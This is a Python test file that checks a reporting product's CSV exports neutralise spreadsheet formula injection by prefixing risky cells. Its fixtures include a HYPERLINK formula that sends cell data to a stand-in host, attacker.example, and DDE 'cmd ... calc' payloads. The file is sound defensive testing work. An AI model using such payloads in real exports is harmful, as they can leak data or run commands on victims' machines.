"""M18-T03b: CSV cells never start a spreadsheet formula (OWASP CSV injection).

Every CSV writer in the product goes through `csv_safe_cell`: a text cell that starts with = + - @ (or a tab or
carriage return) gets a single quote in front. Numbers the code writes itself stay numeric.
"""
from __future__ import annotations

import csv
from io import StringIO

import pytest

from auditex import report_exports, report_render
from auditex.report_exports import _render_csv
from auditex.report_render import _with_temporary_key_notice
from auditex.reporting import csv_safe_cell

HYPERLINK = '=HYPERLINK("http://attacker.example/?d="&A1,"Click")'


def _rows(content: str) -> list[list[str]]:
    return list(csv.reader(StringIO(content)))


def _finding(**overrides):
    row = {
        "id": "rule.x:obj-1",
        "title": "Title",
        "severity": "high",
        "status": "open",
        "rule_id": "rule.x",
        "collector": "collector-x",
        "impact": "Impact",
        "remediation": "Fix.",
        "expected_value": "Expected",
        "evidence_refs": [{"record_key": "section:x-1"}],
    }
    row.update(overrides)
    return row


@pytest.mark.parametrize("prefix", ["=", "+", "-", "@"])
def test_finding_text_starting_with_a_formula_character_is_prefixed(prefix):
    value = f"{prefix}cmd|' /C calc'!A0"
    content = _render_csv({"findings": [_finding(title=value, impact=value, remediation=value, expected_value=value)]})
    header, row = _rows(content)
    cells = dict(zip(header, row, strict=True))
    assert cells["title"] == "'" + value
    assert cells["impact"] == "'" + value
    assert cells["remediation"] == "'" + value
    assert cells["expected_value"] == "'" + value
    assert cells["id"] == "rule.x:obj-1"


def test_hyperlink_payload_in_an_evidence_text_cell_is_neutralised():
    content = _render_csv({"findings": [_finding(title=HYPERLINK, impact=HYPERLINK)]})
    header, row = _rows(content)
    cells = dict(zip(header, row, strict=True))
    assert cells["title"] == "'" + HYPERLINK
    assert cells["impact"] == "'" + HYPERLINK


def test_action_plan_rows_are_neutralised_too():
    content = _render_csv({"action_plan": [_finding(title=HYPERLINK)]})
    rows = _rows(content)
    assert rows[1][1] == "'" + HYPERLINK


def test_tab_and_carriage_return_starts_never_reach_a_cell_raw():
    for lead in ("\t", "\r"):
        content = _render_csv({"findings": [_finding(title=lead + "=cmd()")]})
        title = dict(zip(*_rows(content), strict=True))["title"]
        assert title[0] not in "\t\r=+-@"
    assert csv_safe_cell("\t=cmd()") == "<U+0009>=cmd()"
    assert csv_safe_cell("\r@cmd()") == "<U+000D>@cmd()"


def test_numbers_the_code_writes_stay_numeric():
    assert csv_safe_cell(-5) == "-5"
    assert csv_safe_cell(3) == "3"
    assert csv_safe_cell(-1.5) == "-1.5"
    content = _render_csv({"findings": [_finding(impact=-5)]})
    assert dict(zip(*_rows(content), strict=True))["impact"] == "-5"


def test_ordinary_text_and_empty_cells_are_unchanged():
    assert csv_safe_cell("") == ""
    assert csv_safe_cell("plain text") == "plain text"
    assert csv_safe_cell("a=b") == "a=b"
    assert csv_safe_cell("'=already quoted") == "'=already quoted"


def test_structured_cells_stay_json():
    content = _render_csv({"findings": [_finding(affected_objects=["=a", "b"])]})
    assert dict(zip(*_rows(content), strict=True))["affected_objects"] == '["=a", "b"]'


def test_action_plan_notice_row_goes_through_the_helper(monkeypatch):
    monkeypatch.setattr(report_exports, "CSV_ACTION_PLAN_NOTICE", "=notice()")
    rows = _rows(_render_csv({"action_plan": [_finding()]}))
    assert rows[-1][0] == "row_source"
    assert rows[-1][1] == "'=notice()"


def test_pseudonym_notice_row_goes_through_the_helper(monkeypatch):
    monkeypatch.setattr(report_render, "temporary_key_note", lambda context: "@notice()")
    content = _with_temporary_key_notice(_render_csv({"findings": [_finding()]}), "csv", None)
    rows = _rows(content)
    assert rows[-1][0] == "pseudonym_notice"
    assert rows[-1][1] == "'@notice()"
